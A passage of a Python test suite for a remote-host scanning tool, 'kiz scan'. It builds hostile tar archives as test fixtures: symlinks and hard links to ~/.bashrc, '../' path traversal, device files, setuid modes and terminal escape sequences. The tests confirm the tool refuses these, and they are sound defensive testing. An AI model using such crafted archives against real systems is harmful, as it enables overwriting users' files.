        # an empty list would say "all was read": what was found there before would be dropped unsaid
        app = self.srv / "scripts" / "shop"
        app.mkdir(parents=True)
        (app / "Gemfile.lock").write_text("GEM\n")
        real = shutil.which("find")
        # the Docker files' listing (-maxdepth 3 with -printf)
        (self.root / "bin" / "find").write_text(
            f'#!/usr/bin/env bash\n[[ "$*" == *-maxdepth\\ 3* && "$*" == *-printf* ]] && exit 255\nexec {real} "$@"\n')
        (self.root / "bin" / "find").chmod(0o755)
        r = self.scan(str(app))
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("could not list", r.stderr)
        self.assertFalse((self.root / "bundle.tar").exists())

    def secret_app(self):
        app = self.srv / "scripts" / "shop"
        (app / "data").mkdir(parents=True)
        (app / "Gemfile.lock").write_text("GEM\n")
        (app / ".env").write_text("DB_PASSWORD=x\n")
        (app / "main.rb").write_text("x = 1\n")
        return app

    def test_secrets_on_a_target_sends_none_of_the_apps_files_and_goes_on(self):
        # the apps' files, .env too, went over SSH to this PC and on to kiz server: secret values left the target
        app = self.secret_app()
        r = self.scan(str(app), "--secrets")
        self.assertEqual(r.returncode, 0, r.stderr)                         # a cron with --secrets checks the rest
        out = self.bundle()
        sent = [p.name for p in out.rglob("*")]
        self.assertFalse((out / "src").exists())
        self.assertNotIn(".env", sent)
        self.assertNotIn("main.rb", sent)
        self.assertNotIn("-name coverage", self.ssh_calls())                # no listing of the apps' code either
        meta = json.loads((out / "meta.json").read_text())
        self.assertNotIn("secrets", meta)
        self.assertEqual(len(meta["apps"]), 1)                              # the libraries are still checked

    def test_secrets_on_a_target_is_said_once_before_any_ssh(self):
        app = self.secret_app()
        r = self.scan(str(app), "--secrets", "--skip", str(app / "data"))
        self.assertEqual(r.returncode, 0, r.stderr)
        said = "--secrets no longer sends the apps' files from batch01"
        self.assertEqual(r.stderr.count(said), 1, r.stderr)
        self.assertLess(r.stderr.index(said), r.stderr.index("==> batch01: OS"))
        self.assertIn("the secrets found before are kept", r.stderr)
        self.assertFalse((self.bundle() / "src").exists())

    def test_the_root_folder_is_never_an_app(self):
        # with / as an app, the whole machine would be the app's to read
        # (find stand-in: the real / here is this PC; the apps found are fixed, and nothing may be read from /)
        web = self.srv / "rootapp"
        web.mkdir(parents=True)
        (web / "Gemfile.lock").write_text("GEM\n")
        mark = Path(self.tmp.name) / "read-from-root"
        real = shutil.which("find")
        (self.root / "bin" / "find").write_text(
            f'#!/usr/bin/env bash\nif [[ " $* " == *" -maxdepth 6 "* ]]; then printf "A%s\\0A/\\0" {shlex.quote(str(web))}; exit 0; fi\n'
            f'if [[ "$PWD" == / ]]; then echo "$*" >> {shlex.quote(str(mark))}; exit 1; fi\nexec {real} "$@"\n')
        (self.root / "bin" / "find").chmod(0o755)
        r = self.scan("/")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertFalse(mark.exists(), mark.read_text() if mark.exists() else "")
        apps = json.loads((self.bundle() / "meta.json").read_text())["apps"]
        self.assertEqual(sorted(apps.values()), [str(web)])
        self.assertEqual((self.bundle() / "apps" / next(iter(apps)) / ".kiz-root").read_text(), "/")

    def test_a_scanned_folder_whose_name_is_not_utf8_still_scans(self):
        # the command to skip a folder cannot be printed for such a name: the folder is still named, and the
        # scan goes on (it stopped with "could not list the apps")
        root = Path(os.fsdecode(os.fsencode(str(self.srv)) + b"/s\xe3"))
        (root / "shop").mkdir(parents=True)
        (root / "shop" / "Gemfile.lock").write_text("GEM\n")
        self.lock(root / "data")
        r = self.scan(os.fsdecode(os.fsencode(str(root))))
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("was not checked", r.stderr)
        self.assertIn("cannot be printed as a command to copy", r.stderr)          # and what to do instead
        self.assertNotRegex(r.stderr, r"stop checking (it|them):\n(?!.*\./kiz scan)")
        self.assertEqual(len(json.loads((self.bundle() / "meta.json").read_text())["apps"]), 1)

    def test_a_skip_that_would_break_the_list_or_hide_everything_is_refused(self):
        self.make_apps()
        for bad, why in (("/", "needs a full folder name below /"), ("/srv/a\nweb", "one line"),
                         ("relative/x", "starting with /"), (str(self.srv / "scripts"), "would skip all of")):
            with self.subTest(bad=bad):
                r = self.scan(str(self.srv / "scripts"), "--skip", bad)
                self.assertNotEqual(r.returncode, 0)
                self.assertIn(why, r.stderr)                         # the check that stopped it
                self.assertFalse((self.root / "bundle.tar").exists())

    def test_a_skip_without_a_folder_to_scan_says_so(self):
        r = self.scan("--skip", str(self.srv / "x"))
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("./kiz scan batch01 <folder> --skip", r.stderr)

    def test_a_folder_given_that_cannot_be_opened_is_said_without_a_skip(self):
        # skipping the folder asked for would hide all of it: say so, and what to check
        locked = self.lock(self.srv / "scripts")
        r = self.scan(str(locked))
        self.assertIn(f"{locked} itself", r.stderr)
        self.assertNotIn("--skip", r.stderr)

    def test_a_skipped_folder_is_not_looked_into_and_is_sent_as_not_read(self):
        self.make_apps()
        data = self.srv / "scripts" / "freshrss" / "data"
        self.lock(data / "cache")
        (data / "app").mkdir()
        (data / "app" / "Gemfile.lock").write_text("GEM\n")                  # inside the skipped folder: not an app
        r = self.scan(str(self.srv / "scripts"), "--skip", str(data))
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn("not checked", r.stderr)
        meta = json.loads((self.bundle() / "meta.json").read_text())
        self.assertNotIn(str(data / "app"), json.dumps(meta["apps"]))
        self.assertEqual(meta["unread"], [str(data.resolve())])             # kiz server keeps what it has there

    def test_a_skipped_folder_inside_an_app_sends_no_docker_files(self):
        # --skip is for folders that hold data: nothing is read from them (CodeRabbit, PR #2)
        app = self.srv / "scripts" / "shop"
        (app / "data" / "deep").mkdir(parents=True)
        (app / "Gemfile.lock").write_text("GEM\n")
        (app / "Dockerfile").write_text("FROM ruby:3\n")
        (app / "data" / "deep" / "Dockerfile").write_text("FROM x\n")
        (app / "data" / "dump.rb").write_text("x = 1\n")
        (app / "main.rb").write_text("x = 1\n")
        r = self.scan(str(app), "--skip", str(app / "data"))
        self.assertEqual(r.returncode, 0, r.stderr)
        out = self.bundle()
        sent = [str(p.relative_to(out)) for p in out.rglob("*") if p.is_file()]
        self.assertIn("apps/shop/Dockerfile", sent)
        self.assertFalse([x for x in sent if "/data/" in x], sent)

    def unreadable_folders(self, parent, *names):
        parent.mkdir(parents=True, exist_ok=True)
        for n in names:
            d = Path(os.fsdecode(os.fsencode(str(parent)) + b"/" + n))
            d.mkdir()
            d.chmod(0)
            self.addCleanup(lambda d=d: d.exists() and d.chmod(0o755))
        if os.access(d, os.R_OK):
            self.skipTest("running as root")
        return [Path(os.fsdecode(os.fsencode(str(parent)) + b"/" + n)) for n in names]

    def test_unreadable_folder_names_from_the_target_are_counted_whole_and_shown_harmless(self):
        # a taken-over target names the folders: a name ending in broken UTF-8 must not swallow the next one (a
        # UTF-8 read), and a terminal escape must not reach the user's screen. Deeper than discovery reaches, so
        # only the Docker files listing names them
        app = self.srv / "deep" / "1" / "2" / "3" / "4" / "app"
        app.mkdir(parents=True)
        (app / "Gemfile.lock").write_text("GEM\n")
        made = self.unreadable_folders(app / "docker", b"a\xe3", b"b")
        r = self.scan(str(self.srv / "deep"), LANG="C.UTF-8", LC_ALL="C.UTF-8")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("2 folder(s) or file(s) of app app were not searched for Docker files", r.stderr)
        self.assertEqual(len(json.loads((self.bundle() / "meta.json").read_text())["unread"]), 2)
        for d in made:
            d.chmod(0o755)
            d.rmdir()
        self.unreadable_folders(app / "docker", b"\x1b]0;x\x07c")
        r = self.scan(str(self.srv / "deep"))
        self.assertIn("1 folder(s) or file(s) of app app were not searched for Docker files", r.stderr)
        self.assertNotIn("\x1b", r.stderr)

    def test_folders_the_ssh_user_cannot_open_are_sent_as_not_read(self):
        self.make_apps()
        cache = self.lock(self.srv / "scripts" / "freshrss" / "data" / "cache")
        r = self.scan(str(self.srv / "scripts"))
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(json.loads((self.bundle() / "meta.json").read_text())["unread"], [str(cache.resolve())])

    def test_a_folder_that_does_not_exist_stops_the_scan(self):
        # a typo would otherwise replace the server's results with "no apps"
        r = self.scan(str(self.srv / "nope"))
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("nope", r.stderr)
        self.assertFalse((self.root / "bundle.tar").exists())

    def test_a_scan_with_no_folder_says_only_the_os_was_checked(self):
        r = self.scan()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("Only the OS", r.stderr)
        self.assertIn("./kiz scan batch01 <folder>", r.stderr)
        self.assertIn("<folder>: a folder on batch01 that holds your programs", r.stderr)   # what to type there



class ScanHostTakesOnlyPlainLockAndDockerFilesTest(unittest.TestCase):
    """./kiz scan <ssh-host> <folder>: a broken-into target cannot write outside kiz's work folder on the PC.

    The target answers the scan with a tar: before, its links were unpacked as they came, and kiz then wrote
    .kiz-root through them, so a target could overwrite the PC user's ~/.bashrc (reproduced 2026-11-17).
    """

    setUp = ScanHostSaysWhatItCannotCheckTest.setUp
    bundle = ScanHostSaysWhatItCannotCheckTest.bundle
    BETTERLEAKS = ScanHostSaysWhatItCannotCheckTest.BETTERLEAKS
    CONNECTED = ScanHostSaysWhatItCannotCheckTest.CONNECTED
    APP = "only plain lock, version and Docker files"
    RPM = "only plain Packages and rpmdb.sqlite files"

    def scan(self, *args, **env):
        # kiz's work folder in a folder of its own: what gets out of it is seen, and none is left behind
        self.tmpdir = Path(self.tmp.name) / "t"
        shutil.rmtree(self.tmpdir, ignore_errors=True)
        self.tmpdir.mkdir()
        for left in ("ssh.log", "sent-once"):
            (self.root / left).unlink(missing_ok=True)
        (self.root / "bundle.tar").unlink(missing_ok=True)
        return ScanHostSaysWhatItCannotCheckTest.scan(self, *args, TMPDIR=env.pop("TMPDIR", str(self.tmpdir)), **env)

    def victim(self):
        # a file and a folder of the PC's user, outside kiz
        home = Path(self.tmp.name) / "pc-home"
        shutil.rmtree(home, ignore_errors=True)
        (home / "bin").mkdir(parents=True)
        (home / ".bashrc").write_text("original\n")
        for made in ("t", "sent"):   # by the test, not by kiz
            (Path(self.tmp.name) / made).mkdir(exist_ok=True)
        self.before = sorted(os.listdir(self.tmp.name))
        return home

    def sent(self, *members, name="sent.tar"):
        """The tar the target sends: (TarInfo fields, data) pairs."""
        path = Path(self.tmp.name) / "sent" / name
        path.parent.mkdir(exist_ok=True)
        with tarfile.open(path, "w", format=tarfile.GNU_FORMAT) as t:
            for fields, data in members:
                fields = dict(fields)
                info = tarfile.TarInfo(fields.pop("name"))
                for k, v in fields.items():
                    setattr(info, k, v)
                if data is not None:
                    info.size = len(data)
                    t.addfile(info, __import__("io").BytesIO(data))
                else:
                    t.addfile(info)
        return path

    def assert_refused(self, r, home, of, takes, named):
        self.assertNotEqual(r.returncode, 0, r.stderr)
        self.assertEqual((home / ".bashrc").read_text(), "original\n")
        self.assertEqual(os.listdir(home / "bin"), [])
        self.assertEqual(sorted(os.listdir(self.tmp.name)), self.before, "nothing new next to kiz's work folder")
        self.assertEqual(os.listdir(self.tmpdir), [], "kiz's work folder is gone")
        self.assertFalse((self.root / "bundle.tar").exists(), "nothing goes to kiz server")
        self.assertIn("sent the tar made here", (self.root / "ssh.log").read_text(), "the tar came from the stand-in")
        for said in ("batch01", of, takes, named, "earlier results are kept"):
            self.assertIn(said, r.stderr)
        self.assertNotIn("Traceback", r.stderr)
        for c in "\x1b\r\x7f\x9b":   # the target's names reach the screen without control characters
            self.assertNotIn(c, r.stderr)

    def test_a_link_or_a_path_outside_from_the_server_writes_nothing_on_the_pc_and_sends_nothing(self):
        lock = ({"name": "./package-lock.json"}, b"{}")
        out = "../../../../escaped/Dockerfile"   # $TMPDIR/kiz-scan.X/apps/web/: 4 up is next to $TMPDIR
        top = str(Path(self.tmp.name) / "escaped" / "Dockerfile")
        # each case: what the target sends (home: the PC user's folder), and the entry the user is told of
        cases = {
            # the attack reproduced: kiz then wrote the folder's name into .kiz-root, that is into ~/.bashrc
            "link .kiz-root": (lambda home: [lock, ({"name": "./.kiz-root", "type": tarfile.SYMTYPE,
                                                    "linkname": str(home / ".bashrc")}, None)], ".kiz-root"),
            "link to a folder": (lambda home: [({"name": "./docker", "type": tarfile.SYMTYPE, "linkname": str(home / "bin")}, None),
                                               ({"name": "./docker/Dockerfile"}, b"evil\n")], "docker"),
            "hard link": (lambda home: [({"name": "./package-lock.json", "type": tarfile.LNKTYPE,
                                         "linkname": str(home / ".bashrc")}, None)], "package-lock.json"),
            "up and out": (lambda home: [({"name": out}, b"evil\n")], out),
            # one up is still inside kiz's work folder, but in the place of another app's files
            "one up": (lambda home: [({"name": "../Dockerfile"}, b"evil\n")], "../Dockerfile"),
            "from the top": (lambda home: [({"name": top}, b"evil\n")], top),
            "fifo": (lambda home: [({"name": "./Dockerfile", "type": tarfile.FIFOTYPE}, None)], "Dockerfile"),
            "device": (lambda home: [({"name": "./Dockerfile", "type": tarfile.CHRTYPE, "devmajor": 1, "devminor": 3}, None)],
                       "Dockerfile"),
            "folder": (lambda home: [({"name": "./docker", "type": tarfile.DIRTYPE, "mode": 0o777}, None)], "docker"),
            "source code": (lambda home: [lock, ({"name": "./src/main.py"}, b"print(1)\n")], "src/main.py"),
            "a lock file below the top": (lambda home: [({"name": "./sub/package-lock.json"}, b"{}")], "sub/package-lock.json"),
            "a Docker file too deep": (lambda home: [({"name": "./a/b/c/Dockerfile"}, b"FROM x\n")], "a/b/c/Dockerfile"),
            "control characters": (lambda home: [({"name": "./\x1b[2J\r\x7f\x9bevil"}, b"x")], "evil"),
            "the same file twice": (lambda home: [lock, lock], "package-lock.json"),
        }
        for case, (members, named) in cases.items():
            with self.subTest(case):
                home = self.victim()
                r = self.scan(str(self.srv / "web"), SENT_TAR=str(self.sent(*members(home))), HOME=str(home))
                self.assert_refused(r, home, "app web", self.APP, named)
                why = {"link .kiz-root": "a link", "link to a folder": "a link", "hard link": "a link",
                       "up and out": "a path outside", "from the top": "a path outside", "one up": "a path outside"}
                if case in why:
                    self.assertIn(f"batch01 sent {why[case]}", r.stderr)

    def test_a_second_app_refused_sends_the_first_one_neither(self):
        home = self.victim()
        (self.srv / "api").mkdir()
        (self.srv / "api" / "Gemfile.lock").write_text("x")
        # the first app's answer is taken, the second's is refused
        good = self.sent(({"name": "./package-lock.json"}, b"{}"), name="good.tar")
        bad = self.sent(({"name": "./bin", "type": tarfile.SYMTYPE, "linkname": str(home / "bin")}, None), name="bad.tar")
        r = self.scan(str(self.srv), SENT_TAR=str(good), SENT_TAR2=str(bad), HOME=str(home))
        second = re.findall(r"==> batch01: app (\S+)", r.stderr)
        self.assertEqual(len(second), 2, r.stderr)
        self.assert_refused(r, home, f"app {second[1]}", self.APP, "bin")

    def test_an_answer_too_big_or_with_too_many_files_is_refused_before_it_is_written(self):
        home = self.victim()
        # the header says 1 GiB and the data never comes: refused on the header, not after filling the disk
        huge = Path(self.tmp.name) / "sent" / "huge.tar"
        huge.parent.mkdir(exist_ok=True)
        info = tarfile.TarInfo("./package-lock.json")
        info.size = 1 << 30
        huge.write_bytes(info.tobuf(format=tarfile.GNU_FORMAT) + b"{}")
        r = self.scan(str(self.srv / "web"), SENT_TAR=str(huge), HOME=str(home))
        self.assert_refused(r, home, "app web", self.APP, "over 256 MB")
        # the files together: each one is under the limit
        two = self.sent(({"name": "./package-lock.json"}, b"\0" * (129 << 20)), ({"name": "./yarn.lock"}, b"\0" * (128 << 20)),
                        name="two.tar")
        # 300 s: writing the first 129 MB took 13 to 187 s alone, more under mutmut's 8 runs at once (2026-12-22)
        r = self.scan(str(self.srv / "web"), SENT_TAR=str(two), HOME=str(home), timeout=300)
        self.assert_refused(r, home, "app web", self.APP, "over 256 MB")
        two.unlink()
        many = self.sent(*[({"name": f"./Dockerfile.{i}"}, b"") for i in range(2001)], name="many.tar")
        r = self.scan(str(self.srv / "web"), SENT_TAR=str(many), HOME=str(home))
        self.assert_refused(r, home, "app web", self.APP, "over 2000 files")

    def test_an_answer_cut_short_or_not_a_tar_is_a_failed_read_not_an_attack(self):
        home = self.victim()
        info = tarfile.TarInfo("./package-lock.json")
        info.size = 100
        cut = Path(self.tmp.name) / "sent" / "cut.tar"
        cut.parent.mkdir(exist_ok=True)
        cut.write_bytes(info.tobuf(format=tarfile.GNU_FORMAT) + b"0123456789")   # the SSH connection dropped
        junk = Path(self.tmp.name) / "sent" / "junk.tar"
        junk.write_bytes(b"bash: tar: command not found\n" * 40)
        for case, path in {"cut short": cut, "not a tar": junk}.items():
            with self.subTest(case):
                r = self.scan(str(self.srv / "web"), SENT_TAR=str(path), HOME=str(home))
                self.assertNotEqual(r.returncode, 0, r.stderr)
                self.assertFalse((self.root / "bundle.tar").exists())
                self.assertIn("could not read every file of app web", r.stderr)
                self.assertIn("earlier results are kept", r.stderr)
                self.assertNotIn(self.APP, r.stderr)
                self.assertNotIn("Traceback", r.stderr)

    def test_the_mode_the_server_gives_a_file_is_not_kept(self):
        r = self.scan(str(self.srv / "web"), SENT_TAR=str(self.sent(({"name": "./package-lock.json", "mode": 0o000}, b"{}"),
                                                                    ({"name": "./Dockerfile", "mode": 0o4777}, b"FROM x\n"),
                                                                    ({"name": "./yarn.lock", "type": tarfile.CONTTYPE}, b"y"))))
        self.assertEqual(r.returncode, 0, r.stderr)
        app = self.bundle() / "apps" / "web"
        self.assertEqual((app / "package-lock.json").read_text(), "{}")   # readable for Trivy
        self.assertEqual((app / "yarn.lock").read_text(), "y")
        self.assertFalse((app / "Dockerfile").stat().st_mode & 0o7000, "no setuid")

    def test_the_lock_version_and_docker_files_a_server_sends_all_arrive(self):
        # what a target that is not broken into sends: the real find and tar on it. Its work folder may sit
        # behind a link (macOS: /var is /private/var).
        app = self.srv / "shop"
        names = [".ruby-version", ".tool-versions", "Docker-Compose.yml", "Dockerfile", "Gemfile.lock", "requirements.txt",
                 "requirements-dev.txt", "package-lock.json", "DOCKERFILE.ci", "Containerfile.dev", "x.DockerFile",
                 "COMPOSE.YML", "docker-compose.prod.yaml", "deploy/compose.prod.yaml", "docker/Dockerfile.prod",
                 "docker/web/app.dockerfile", "ops dir/compose.yml", "\udcff/Dockerfile", "a/b/Dockerfile", "empty/Dockerfile",
                 "l" * 90 + "/" + "o" * 90 + "/Dockerfile"]
        for rel in names:
            path = os.fsencode(app / rel)
            os.makedirs(os.path.dirname(path), exist_ok=True)
            with open(path, "wb") as f:
                f.write(b"" if rel.startswith("empty/") else os.fsencode(rel) + b"\n")
        os.link(app / "Dockerfile", app / "docker" / "Dockerfile")   # the same file twice: tar sends a hard link
        names.append("docker/Dockerfile")
        (app / "a/b/c").mkdir(parents=True)
        (app / "a/b/c/Dockerfile").write_text("too deep: the search goes 3 down")
        behind = Path(self.tmp.name) / "tmp-link"
        (Path(self.tmp.name) / "tmp-real").mkdir()
        behind.symlink_to(Path(self.tmp.name) / "tmp-real")
        r = self.scan(str(app), TMPDIR=str(behind))
        self.assertEqual(r.returncode, 0, r.stderr)
        got = self.bundle() / "apps" / "shop"
        sent = sorted(os.fsdecode(os.path.relpath(os.path.join(d, f), os.fsencode(got))) for d, _, fs in os.walk(os.fsencode(got))
                      for f in fs if not f.startswith(b".kiz-"))
        self.assertEqual(sent, sorted(names))
        self.assertEqual(os.fsencode(got / "\udcff/Dockerfile"), os.fsencode(got) + b"/\xff/Dockerfile")
        self.assertEqual((got / "\udcff/Dockerfile").read_bytes(), b"\xff/Dockerfile\n")
        self.assertEqual((got / "docker" / "Dockerfile").read_text(), "Dockerfile\n")
        self.assertEqual((got / "empty" / "Dockerfile").read_bytes(), b"")
        self.assertEqual((got / ".kiz-root").read_text(), str(app))
        self.assertEqual(os.listdir(Path(self.tmp.name) / "tmp-real"), [])

    def test_the_rpm_database_comes_as_plain_files_only(self):
        r = self.scan(SENT_RPM_TAR=str(self.sent(({"name": "Packages"}, b"db"), ({"name": "rpmdb.sqlite"}, b"sq"))))
        self.assertEqual(r.returncode, 0, r.stderr)
        rpm = self.bundle() / "rootfs" / "var" / "lib" / "rpm"
        self.assertEqual(((rpm / "Packages").read_bytes(), (rpm / "rpmdb.sqlite").read_bytes()), (b"db", b"sq"))
        for case, (members, named) in {
            "link": (lambda home: [({"name": "Packages", "type": tarfile.SYMTYPE, "linkname": str(home / ".bashrc")}, None)],
                     "Packages"),
            "hard link": (lambda home: [({"name": "Packages", "type": tarfile.LNKTYPE, "linkname": str(home / ".bashrc")}, None)],
                          "Packages"),
            "device": (lambda home: [({"name": "Packages", "type": tarfile.CHRTYPE, "devmajor": 1, "devminor": 3}, None)],
                       "Packages"),
            "below": (lambda home: [({"name": "Packages/x"}, b"db")], "Packages/x"),
            "twice": (lambda home: [({"name": "Packages"}, b"db"), ({"name": "Packages"}, b"db")], "Packages"),
            "another file": (lambda home: [({"name": "Packages"}, b"db"), ({"name": "../../../../../../.bashrc"}, b"evil\n")],
                             ".bashrc"),
            "control characters": (lambda home: [({"name": "\x1b[2J\r\x9bevil"}, b"x")], "evil"),
        }.items():
            with self.subTest(case):
                home = self.victim()
                r = self.scan(SENT_RPM_TAR=str(self.sent(*members(home))), HOME=str(home))
                self.assert_refused(r, home, "the rpm database", self.RPM, named)
        home = self.victim()
        info = tarfile.TarInfo("Packages")   # the header says over 1 GiB and the data never comes
        info.size = (1 << 30) + 1
        huge = Path(self.tmp.name) / "sent" / "huge.tar"
        huge.write_bytes(info.tobuf(format=tarfile.GNU_FORMAT) + b"db")
        r = self.scan(SENT_RPM_TAR=str(huge), HOME=str(home))
        self.assert_refused(r, home, "the rpm database", self.RPM, "over 1024 MB")

    def test_an_rpm_server_that_sends_nothing_has_its_packages_kept_not_emptied(self):
        # no tar there, or no database it can read: "no packages" would show no OS vulnerability
        empty = Path(self.tmp.name) / "sent" / "empty.tar"
        empty.parent.mkdir(exist_ok=True)
        empty.write_bytes(b"")
        r = self.scan(SENT_RPM_TAR=str(empty))
        self.assertNotEqual(r.returncode, 0, r.stderr)
        self.assertFalse((self.root / "bundle.tar").exists())
        self.assertIn("could not read the rpm database of batch01", r.stderr)
        self.assertIn("earlier results are kept", r.stderr)

    def test_a_folder_in_place_of_a_file_sent_before_is_refused_as_such(self):
        home = self.victim()
        for case, second in {"below a file": "./compose.yml/Dockerfile", "deeper": "./Dockerfile/x/Dockerfile"}.items():
            with self.subTest(case):
                first = second.split("/")[1]
                r = self.scan(str(self.srv / "web"), SENT_TAR=str(self.sent(({"name": "./" + first}, b"x"), ({"name": second}, b"y"))),
                              HOME=str(home))
                self.assert_refused(r, home, "app web", self.APP, second)
                self.assertIn("a file where a folder is", r.stderr)
                self.assertNotIn("case", r.stderr)

    def test_the_unpacking_runs_on_the_python_of_macos(self):
        # macOS has python3 3.9 (Command Line Tools): nothing newer in the Python that scan-host.sh runs
        import ast
        src = (REPO / "scripts" / "scan-host.sh").read_text()
        code = re.search(r"^unpack_py='\n(.*?)^'\n", src, re.S | re.M)
        self.assertIsNotNone(code)
        ast.parse(code[1], feature_version=(3, 9))
        self.assertNotIn("filter", code[1])   # tarfile's filters came with 3.12


# a target's /etc, as each OS has it: Trivy tells Debian by debian_version, Ubuntu by lsb-release and Amazon Linux by
# system-release (os-release alone: "Unsupported os", no OS vulnerability shown); Rocky by os-release alone
TARGET_ETCS = {
    "debian": {"os-release": 'ID=debian\nVERSION_ID="12"\n', "debian_version": "12.8\n"},
    "ubuntu": {"os-release": 'ID=ubuntu\nVERSION_ID="22.04"\n', "debian_version": "bookworm/sid\n",
               "lsb-release": "DISTRIB_ID=Ubuntu\nDISTRIB_RELEASE=22.04\n"},
    "amazon": {"os-release": 'ID="amzn"\nVERSION_ID="2023"\n',
               "system-release": "Amazon Linux release 2023.6.20250203 (Amazon Linux)\n"},
    "rocky": {"os-release": 'ID="rocky"\nVERSION_ID="9.5"\n', "redhat-release": "Rocky Linux release 9.5 (Blue Onyx)\n"},
}
RPM_OSES = {"amazon", "rocky"}


class ScanHostSendsTheFilesTrivyTellsTheOsByTest(unittest.TestCase):
    """./kiz scan <ssh-host>: the PC's scan sends what Trivy needs to tell the target's OS. Before, it sent os-release
    and lsb-release only, so a Debian or Amazon Linux server showed no OS vulnerability at all (Trivy 0.76.2,
    2026-12-02), and the ledger names this scan as the way around when the kiz agent cannot send the OS list."""

    setUp = ScanHostSaysWhatItCannotCheckTest.setUp
    bundle = ScanHostSaysWhatItCannotCheckTest.bundle
    BETTERLEAKS = ScanHostSaysWhatItCannotCheckTest.BETTERLEAKS
    CONNECTED = ScanHostSaysWhatItCannotCheckTest.CONNECTED

    def scan_os(self, os_name, system_link=None, TARGET_USR_LIB=None, **files):
        """./kiz scan batch01 of a target with that OS's /etc (files: more of it, or None to leave one out;
        system_link: its system-release a link to that file)"""
        etc = Path(self.tmp.name) / f"etc-{os_name}"
        shutil.rmtree(etc, ignore_errors=True)
        etc.mkdir()
        for name, text in {**TARGET_ETCS[os_name], **files}.items():
            if text is not None:
                (etc / name).write_text(text)
        if system_link:
            (etc / "system-release").unlink(missing_ok=True)
            (etc / "system-release").symlink_to(system_link)
        env = {"TARGET_ETC": str(etc), "TARGET_USR_LIB": TARGET_USR_LIB}
        if os_name in RPM_OSES:
            rpm = Path(self.tmp.name) / "rpm.tar"
            with tarfile.open(rpm, "w") as t:
                info = tarfile.TarInfo("rpmdb.sqlite")
                info.size = 2
                t.addfile(info, __import__("io").BytesIO(b"sq"))
            env["SENT_RPM_TAR"] = str(rpm)
        (self.root / "bundle.tar").unlink(missing_ok=True)
        r = self.last = ScanHostSaysWhatItCannotCheckTest.scan(self, **env)
        self.assertEqual(r.returncode, 0, r.stderr)
        sent = self.bundle() / "rootfs" / "etc"
        return {p.name: p.read_text() for p in sent.iterdir()}

    def test_each_os_sends_the_files_trivy_tells_it_by_as_the_target_has_them(self):
        for os_name, wanted in {
            "debian": {"os-release", "debian_version"},
            "ubuntu": {"os-release", "debian_version", "lsb-release"},
            "amazon": {"os-release", "system-release"},
            "rocky": {"os-release"},                       # its redhat-release is not needed: os-release tells it
        }.items():
            with self.subTest(os_name):
                sent = self.scan_os(os_name)
                self.assertEqual(set(sent), wanted)          # none made up empty where the target has none
                if os_name == "ubuntu":                      # what the kiz agent sends, the PC's scan sends too
                    from kiz_core import agent_files
                    self.assertLessEqual({n.removeprefix("etc/") for n in agent_files.OS_MORE}, set(sent))
                for name in wanted:
                    self.assertEqual(sent[name], TARGET_ETCS[os_name][name])

    def test_a_file_the_target_makes_huge_is_cut(self):
        # a broken-into target: a few bytes tell the OS, so no more than the kiz agent sends of them (64 KiB)
        huge = "".join(f"{i:07d}\n" for i in range(1 << 17))          # 1 MiB, each part told from the others
        for name in ("debian_version", "lsb-release", "system-release"):
            with self.subTest(name):
                sent = self.scan_os("ubuntu", **{name: huge})
                self.assertEqual(sent[name], huge[:65536])

    def test_a_file_the_target_has_but_cannot_be_read_stops_the_scan(self):
        # read as "none there", Trivy would tell no OS and the server would show no OS vulnerability: the scan stops
        # and kiz server keeps what it showed
        etc = Path(self.tmp.name) / "etc-locked"
        etc.mkdir()
        for name, text in TARGET_ETCS["debian"].items():
            (etc / name).write_text(text)
        (etc / "debian_version").chmod(0)
        self.addCleanup((etc / "debian_version").chmod, 0o644)
        if os.access(etc / "debian_version", os.R_OK):
            self.skipTest("root reads any file")
        r = ScanHostSaysWhatItCannotCheckTest.scan(self, TARGET_ETC=str(etc))
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("could not read /etc/debian_version of batch01", r.stderr)
        self.assertIn("earlier results are kept", r.stderr)
        self.assertFalse((self.root / "bundle.tar").exists(), "nothing goes to kiz server")

    def test_a_link_to_a_release_file_is_followed_and_amazon_linux_2023_s_usr_lib_one_is_read(self):
        # Amazon Linux 2023 keeps system-release in /usr/lib (Trivy reads it there too); /etc's is a link to it
        usr_lib = Path(self.tmp.name) / "usr-lib"
        usr_lib.mkdir()
        (usr_lib / "system-release").write_text(TARGET_ETCS["amazon"]["system-release"])
        for case in ("link in /etc", "only in /usr/lib"):
            with self.subTest(case):
                if case == "link in /etc":
                    sent = self.scan_os("amazon", system_link=usr_lib / "system-release", TARGET_USR_LIB=str(usr_lib))
                else:
                    sent = self.scan_os("amazon", **{"system-release": None}, TARGET_USR_LIB=str(usr_lib))
                self.assertEqual(sent["system-release"], TARGET_ETCS["amazon"]["system-release"])

    def test_a_link_to_another_file_stops_the_scan_and_sends_none_of_it(self):
        # only release files: a link to any other file would send up to 64 KiB of it (a password, a key) to kiz server
        secret = Path(self.tmp.name) / "app.conf"
        secret.write_text("password=hunter2\n")
        (self.root / "bundle.tar").unlink(missing_ok=True)
        with self.assertRaises(AssertionError):
            self.scan_os("amazon", system_link=secret)
        self.assertIn("could not read /etc/system-release of batch01 as a release file", self.last.stderr)
        self.assertFalse((self.root / "bundle.tar").exists(), "nothing goes to kiz server")
        self.assertNotIn("hunter2", self.last.stdout + self.last.stderr)

    def test_a_package_database_there_but_unreadable_stops_the_scan(self):
        # read as "no database", the scan would replace the server's OS vulnerability cards with none
        for db in ("dpkg/status", "rpm/rpmdb.sqlite"):
            with self.subTest(db):
                var_lib = Path(self.tmp.name) / f"var-lib-{db.split('/')[0]}"
                (var_lib / db).parent.mkdir(parents=True)
                (var_lib / db).write_text("x")
                (var_lib / db).chmod(0)
                self.addCleanup((var_lib / db).chmod, 0o644)
                if os.access(var_lib / db, os.R_OK):
                    self.skipTest("root reads any file")
                etc = Path(self.tmp.name) / f"etc-db-{db.split('/')[0]}"
                etc.mkdir()
                (etc / "os-release").write_text(TARGET_ETCS["debian"]["os-release"])
                (self.root / "bundle.tar").unlink(missing_ok=True)
